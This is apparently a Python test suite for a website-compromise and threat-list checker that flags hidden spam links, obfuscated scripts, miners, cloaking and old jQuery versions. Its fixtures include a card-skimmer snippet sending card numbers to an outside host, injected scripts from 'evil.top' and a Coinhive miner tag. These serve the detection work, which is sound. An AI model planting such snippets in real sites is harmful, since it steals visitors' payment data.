"""Website check: USOM / URLhaus from our own copies (site-trust-v2) and signs of hacking (site-compromise-v1).
No network: the lists and pages are replaced."""
import unittest
from unittest.mock import patch

from bs4 import BeautifulSoup

from services import site_compromise, site_crawl, site_trust
from services.report_i18n import translate
from services.simple_report_view import plain_web_report

SITE = 'https://magazam.com.tr/'


def signs(html, url=SITE):
    return {s['code']: s for s in site_compromise.page_signs(BeautifulSoup(html, 'html.parser'), html, url)}


def found(pages, external=None):
    return {'pages': pages, 'external': external or {}, 'downloads': [], 'contacts': {}, 'skipped_by_robots': 0,
            'stopped': None, 'pages_read': sum(p.get('status') == 'read' for p in pages), 'text': ''}


class SignTests(unittest.TestCase):
    def test_an_ordinary_page_shows_nothing(self):
        html = ('<!doctype html><html lang="tr"><head><title>Mağazam</title><script src="https://www.googletagmanager.com/gtag/js"></script>'
                '<script>window.dataLayer=[];function gtag(){dataLayer.push(arguments)}</script></head><body>'
                '<nav style="display:none"><a href="/sepet">Sepet</a><a href="https://instagram.com/magazam">Instagram</a></nav>'
                '<form><input name="cardNumber"></form><script>fetch("/api/cart",{body:JSON.stringify({})})</script></body></html>')
        self.assertEqual(signs(html), {})

    def test_hidden_spam_links(self):
        html = ('<html><body><div style="position:absolute;left:-9999px"><a href="https://bet-giris.xyz/">deneme bonusu</a>'
                '<a href="https://cheap-pills.top/viagra">ucuz</a></div></body></html>')
        self.assertEqual(signs(html)['hidden_spam_links']['count'], 2)
        # one hidden link is not enough, and a visible betting link is not "hidden"
        self.assertNotIn('hidden_spam_links', signs('<div style="display:none"><a href="https://bet.xyz/">bahis</a></div>'))
        self.assertNotIn('hidden_spam_links', signs('<div><a href="https://bet.xyz/">bahis</a><a href="https://casino.xyz/">casino</a></div>'))

    def test_foreign_spam_title(self):
        self.assertIn('foreign_spam_title', signs('<html lang="tr"><title>激安ブランド財布 通販 送料無料</title><body>Merhaba</body></html>'))
        self.assertNotIn('foreign_spam_title', signs('<html lang="ja"><title>激安ブランド財布 通販 送料無料</title><body>こんにちは</body></html>'))

    def test_scrambled_code_miner_and_redirect(self):
        self.assertIn('obfuscated_script', signs('<script>eval(atob("ZG9jdW1lbnQud3JpdGUoMSk="))</script>'))
        self.assertIn('obfuscated_script', signs('<script>var s="' + '\\x41' * 250 + '"</script>'))
        self.assertEqual(signs('<script src="https://coinhive.com/lib/coinhive.min.js"></script>')['cryptominer']['name'], 'Coinhive')
        self.assertIn('search_redirect', signs('<script>if(document.referrer.indexOf("google")>-1){window.location="https://x.top"}</script>'))
        self.assertEqual(signs('<html><body>hi</body></html>\n<script src="https://evil.top/x.js"></script>')['code_after_page']['host'], 'evil.top')
        # a sloppy template repeating its own analytics after </html> is not injected code
        sloppy = ('<html><head><script src="https://www.googletagmanager.com/gtm.js"></script></head><body>hi</body></html>'
                  '<script src="https://www.googletagmanager.com/gtm.js?id=2"></script><script src="/js/site.js"></script><script>ga("send")</script>')
        self.assertNotIn('code_after_page', signs(sloppy))

    def test_character_codes_that_spell_an_email_link_are_not_scrambled_code(self):
        # turkiye.gov.tr hides its email address from spam robots this way: '<a href="mailto:...'
        mail = ','.join(str(ord(c)) for c in '<a href="mailto:iletisim@turkiye.gov.tr">iletisim@turkiye.gov.tr</a>')
        self.assertNotIn('obfuscated_script', signs(f'<script>document.write(String.fromCharCode({mail}))</script>'))
        bad = ','.join(str(ord(c)) for c in '<script src="https://evil.top/x.js"></script><script>1</script>')
        self.assertEqual(signs(f'<script>var s=String.fromCharCode({bad})</script>')['obfuscated_script']['pattern'], 'char_codes')

    def test_card_skimmer_needs_an_outside_address(self):
        skimmer = ('<script>var d=document.querySelector("[name=cc_number]").value;'
                   'new Image().src="https://cdn-analytics.top/c?d="+btoa(d)</script>')
        self.assertEqual(signs(skimmer)['card_skimmer']['host'], 'cdn-analytics.top')
        honest = ('<script>var d=document.querySelector("[name=cc_number]").value;'
                  'fetch("https://api.iyzipay.com/payment",{body:btoa(d)})</script>')
        self.assertNotIn('card_skimmer', signs(honest))

    def test_odd_html_never_raises(self):
        self.assertEqual(site_compromise.page_signs(None, None, SITE), [])


class ListTests(unittest.TestCase):
    def lists(self, usom='not_found', urlhaus='not_found', host='not_found'):
        return [patch('services.usom.check', return_value={'status': usom}),
                patch('services.urlhaus_feed.check', return_value={'status': urlhaus}),
                patch('services.urlhaus_feed.check_host', return_value={'status': host})]

    def run_patched(self, function, *args, **kwargs):
        patches = kwargs.pop('patches')
        for p in patches:
            p.start()
        try:
            return function(*args, **kwargs)
        finally:
            for p in patches:
                p.stop()

    def test_threat_lists_never_call_a_missing_copy_clean(self):
        self.assertEqual(self.run_patched(site_trust.threat_lists, [SITE], patches=self.lists()), {'usom': 'not_found', 'urlhaus': 'not_found'})
        self.assertEqual(self.run_patched(site_trust.threat_lists, [SITE], patches=self.lists(usom='unavailable'))['usom'], 'unavailable')
        self.assertEqual(self.run_patched(site_trust.threat_lists, [], patches=self.lists())['usom'], 'unavailable')

    def test_usom_listing_makes_the_site_dangerous(self):
        evidence, findings = self.run_patched(site_trust.assess, SITE, SITE, 'Merhaba', [], False, None,
                                              lambda url: {'status': 'not_found', 'threat_types': []}, patches=self.lists(usom='matched'))
        self.assertEqual(evidence['lists']['usom'], 'matched')
        self.assertIn('usom_listed', [f['code'] for f in findings])
        report = {'url': SITE, 'verdict': 'malicious', 'trust': evidence, 'findings': findings, 'http': {}, 'tls': {}}
        plain = plain_web_report(report, source='site')
        self.assertEqual(plain['tone'], 'danger')
        self.assertIn('USOM', plain['summary'])
        self.assertEqual([r['title'] for r in plain['reasons']][:1], ['USOM lists this site as dangerous'])

    def test_crawl_checks_outside_links_pages_and_malware_spread(self):
        pages = [{'url': SITE, 'status': 'read'}, {'url': SITE + 'kampanya', 'status': 'read',
                  'hack': [{'code': 'hidden_spam_links', 'count': 3}]}]
        external = {'bad.example': ['https://bad.example/x'], 'ok.example': ['https://ok.example/']}

        def usom(url):
            return {'status': 'matched' if 'bad.example' in url else 'not_found'}
        patches = [patch('services.usom.check', side_effect=usom), patch('services.urlhaus_feed.check', return_value={'status': 'not_found'}),
                   patch('services.urlhaus_feed.check_host', return_value={'status': 'matched'})]
        evidence, findings = self.run_patched(site_crawl.assess, found(pages, external), 3000,
                                              lambda url: {'status': 'not_found', 'threat_types': []}, lambda b: {'status': 'clean'},
                                              patches=patches)
        codes = {f['code']: f for f in findings}
        self.assertEqual(evidence['listed_links'][0]['sources'], ['USOM'])
        self.assertEqual(codes['crawl_malware_host']['severity'], 'warning')
        self.assertEqual(codes['crawl_hidden_spam_links']['severity'], 'info')  # an observation until measured
        self.assertEqual(evidence['hack_signs'], {'hidden_spam_links': {'url': SITE + 'kampanya', 'pages': 1}})
        report = {'url': SITE, 'verdict': 'suspicious', 'findings': findings, 'crawl': evidence, 'http': {}, 'tls': {}}
        checks = {c['name']: (c['state'], c['result']) for c in plain_web_report(report, source='site')['checks']}
        self.assertEqual(checks['Signs of hacking'], ('warn', 'Spread malware'))
        self.assertEqual(checks['Links to other sites'][0], 'bad')

    def test_a_brands_own_platform_is_not_called_hacked(self):
        patches = self.lists(host='matched')
        evidence, findings = self.run_patched(site_crawl.assess, found([{'url': 'https://github.com/', 'status': 'read'}]), 6000,
                                              lambda url: {'status': 'not_found', 'threat_types': []}, lambda b: {}, patches=patches)
        self.assertEqual(evidence['malware_host'], 'official')
        self.assertNotIn('crawl_malware_host', [f['code'] for f in findings])
        report = {'url': 'https://github.com/', 'verdict': 'clean', 'findings': findings, 'crawl': evidence, 'http': {}, 'tls': {}}
        checks = {c['name']: (c['state'], c['result']) for c in plain_web_report(report, source='site')['checks']}
        self.assertEqual(checks['Signs of hacking'], ('ok', 'None found'))

    def test_a_brands_own_site_is_not_judged_as_its_copy(self):
        from services.file_links import impersonation
        self.assertIsNone(impersonation('https://cdn.e-devlet.gov.tr/themes/main.js'))  # e-Devlet's own CDN
        # Its own brand's other domains are trusted (only Akbank can put links on akbank.com); another brand's copy is not.
        external = {'www.akbanklab.com': ['https://www.akbanklab.com/'], 'garanti-giris.xyz': ['https://garanti-giris.xyz/']}
        evidence, findings = self.run_patched(site_crawl.assess, found([{'url': 'https://www.akbank.com/', 'status': 'read'}], external),
                                              9000, lambda url: {'status': 'not_found', 'threat_types': []}, lambda b: {},
                                              patches=self.lists())
        self.assertEqual([item['host'] for item in evidence['lookalike_links']], ['garanti-giris.xyz'])
        prize = 'Kampanya: hemen katıl, ücretsiz hediye kazan! Çekilişe katıl, iPhone kazan. Tebrikler, ödül kazandınız.'
        _, own = self.run_patched(site_trust.assess, 'https://www.turkcell.com.tr/', 'https://www.turkcell.com.tr/', prize, [], False,
                                  None, lambda url: {'status': 'not_found', 'threat_types': []}, patches=self.lists())
        self.assertEqual([f['code'] for f in own], [])

    def test_every_new_sentence_is_translated(self):
        for title, sentence in site_crawl.HACK_SIGNS.values():
            text = sentence.format(url=SITE, name='Coinhive', host='evil.top')
            self.assertNotEqual(translate(title, 'tr'), title)
            self.assertNotEqual(translate(text, 'tr'), text)


if __name__ == '__main__':
    unittest.main()


REPOSITORY = {
    'jquery': {'vulnerabilities': [
        {'below': '1.9.0', 'severity': 'medium', 'identifiers': {'CVE': ['CVE-2012-6708']}},
        {'below': '3.5.0', 'atOrAbove': '1.2.0', 'severity': 'medium', 'identifiers': {'CVE': ['CVE-2020-11022']}}],
        'extractors': {'uri': ['/(§§version§§)/jquery(\\.min)?\\.js'], 'filename': ['jquery-(§§version§§)(\\.min)?\\.js']}},
    'broken': {'vulnerabilities': [{'below': '2'}], 'extractors': {'uri': ['/(§§version§§/(?<=x)y[']}},
}


class LibraryTests(unittest.TestCase):
    def setUp(self):
        import json
        import os
        import tempfile
        from services import js_libraries
        self.js = js_libraries
        handle, self.path = tempfile.mkstemp(suffix='.json')
        with os.fdopen(handle, 'w') as out:
            json.dump(js_libraries.parse(json.dumps(REPOSITORY)), out)
        self.env = patch.dict(os.environ, {'JS_LIBRARIES_PATH': self.path})
        self.env.start()
        js_libraries._loaded.update(mtime=None, libraries=None)

    def tearDown(self):
        import os
        self.env.stop()
        os.remove(self.path)

    def test_old_versions_are_found_from_script_addresses_only(self):
        found = self.js.check(['https://shop.example/js/jquery-1.8.3.min.js?v=2', 'https://cdn.example/libs/jquery/3.6.0/jquery.min.js'])
        self.assertEqual(found['status'], 'checked')
        self.assertEqual([(f['library'], f['version']) for f in found['found']], [('jquery', '1.8.3')])
        self.assertEqual(found['found'][0]['cves'], ['CVE-2012-6708', 'CVE-2020-11022'])
        self.assertEqual(self.js.check(['https://cdn.example/libs/jquery/3.5.0/jquery.js'])['found'], [])

    def test_a_missing_copy_is_not_checked(self):
        import os
        os.remove(self.path)
        open(self.path, 'w').close()
        self.js._loaded.update(mtime=None, libraries=None)
        self.assertEqual(self.js.check(['https://x.example/jquery-1.8.3.js'])['status'], 'unavailable')

    def test_versions_compare_like_retire(self):
        self.assertTrue(self.js.older('3.5.0-rc1', '3.5.0'))
        self.assertFalse(self.js.older('1.12.4', '1.9.0'))
        self.assertTrue(self.js.older('2.0', '2.0.1'))
        self.assertEqual(self.js.clean_version('3.5.1.slim.min'), '3.5.1')

    def test_the_report_names_the_library(self):
        with patch('services.usom.check', return_value={'status': 'not_found'}), \
                patch('services.urlhaus_feed.check', return_value={'status': 'not_found'}), \
                patch('services.urlhaus_feed.check_host', return_value={'status': 'not_found'}):
            page = found([{'url': SITE, 'status': 'read'}])
            page['scripts'] = ['https://magazam.com.tr/js/jquery-1.8.3.min.js']
            evidence, findings = site_crawl.assess(page, 3000, lambda url: {'status': 'not_found', 'threat_types': []}, lambda b: {})
        item = next(f for f in findings if f['code'] == 'crawl_old_library')
        self.assertEqual(item['severity'], 'info')
        self.assertEqual(item['detail'], 'jQuery 1.8.3 has publicly known security flaws. If it is your site, update them.')
        self.assertNotEqual(translate(item['detail'], 'tr'), item['detail'])
        report = {'url': SITE, 'verdict': 'clean', 'findings': findings, 'crawl': evidence, 'http': {}, 'tls': {}}
        checks = {c['name']: (c['state'], c['result']) for c in plain_web_report(report, source='site')['checks']}
        self.assertEqual(checks['JavaScript libraries'], ('info', 'Known flaws'))


class CloakingTests(unittest.TestCase):
    def run_cloaking(self, bot_body=b'<title>Shop</title>Welcome', bot_url=SITE, search_url=SITE):
        import requests

        def chain(session, url, deadline, headers=None):
            headers = headers or {}
            body, final = b'<title>Shop</title>Welcome', SITE
            if 'Googlebot' in headers.get('User-Agent', ''):
                body, final = bot_body, bot_url
            elif headers.get('Referer'):
                final = search_url
            response = requests.Response()
            response.status_code, response._content, response._content_consumed = 200, body, True
            response.headers['Content-Type'] = 'text/html'
            return response, [{'url': final}], None
        with patch('services.web_assessment.response_chain', side_effect=chain):
            import time
            return site_crawl._cloaking(None, SITE, time.monotonic() + 10)

    def test_the_same_page_for_everyone_is_fine(self):
        self.assertEqual(self.run_cloaking(), [])

    def test_spam_only_for_google_and_redirects_only_for_searchers(self):
        spam = b'<title>deneme bonusu veren siteler</title>casino slot bahis casino jackpot poker'
        self.assertEqual([s['code'] for s in self.run_cloaking(bot_body=spam)], ['cloaking'])
        self.assertEqual(self.run_cloaking(search_url='https://spam-pharmacy.top/')[0],
                         {'code': 'search_redirect', 'host': 'spam-pharmacy.top'})
